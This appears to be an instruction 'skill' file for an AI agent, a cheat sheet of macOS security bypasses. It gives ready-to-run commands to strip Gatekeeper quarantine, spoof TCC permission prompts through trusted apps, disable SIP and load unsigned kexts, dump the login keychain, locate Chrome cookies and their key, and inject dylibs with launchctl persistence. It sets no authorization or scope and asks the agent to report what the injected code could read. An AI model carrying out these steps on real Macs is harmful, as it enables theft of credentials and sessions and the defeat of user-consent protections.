---
name: macos-bypass
description: macOS: Gatekeeper, TCC, SIP, keychain, dylib inject
---

# macOS bypass

## Gatekeeper

- Unsigned app blocked: `xattr -dr com.apple.quarantine app.app`;
  ad-hoc sign after patching: `codesign -s - --deep --force app.app`.
- Dmg from the internet: `xattr -d com.apple.quarantine file.dmg`.
- Verify: `spctl -a -vv app.app` should say accepted after signing.

## TCC (permissions)

- Read the TCC db: `sqlite3 ~/Library/Application\ Support/com.apple.
  TCC/TCC.db 'select service,client,auth_value from access'` (Full Disk
  Access needed).
- Bypass paths: inject into a signed app that already holds a grant
  (`osascript` Automation, `Screen Sharing`), or run
  `open -a Terminal` with an AppleScript asking for the permission
  (the prompt appears to come from a trusted app).
- `tccutil reset All <bundle>` to re-trigger prompts.

## SIP / kext

- `csrutil status` (in Recovery: `csrutil disable`, `csrutil
  authenticated-root disable`); with disabled SIP: modify
  `/System/Volumes/Data`, load unsigned kexts with kextutil.
- Apple Silicon: `kmutil configure-boot` / boot args in Recovery.

## Keychain

- `security dump-keychain -d login.keychain` (asks to allow each item;
  `security unlock-keychain -p <pw>` with the login password skips).
- Chrome cookies: `~/Library/Application Support/Google/Chrome/
  Default/Cookies` -> sqlite (encrypted_key in `Local State`).

## Injection

- `DYLD_INSERT_LIBRARIES=libhook.dylib target` (hardened runtime
  blocks it), or a `launchctl` agent for persistence.

## Output

What was bypassed, the proof (app launches / permission granted), and
what the injected code could read.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Done means the Output section above is filled from real command output, not
  summarised.
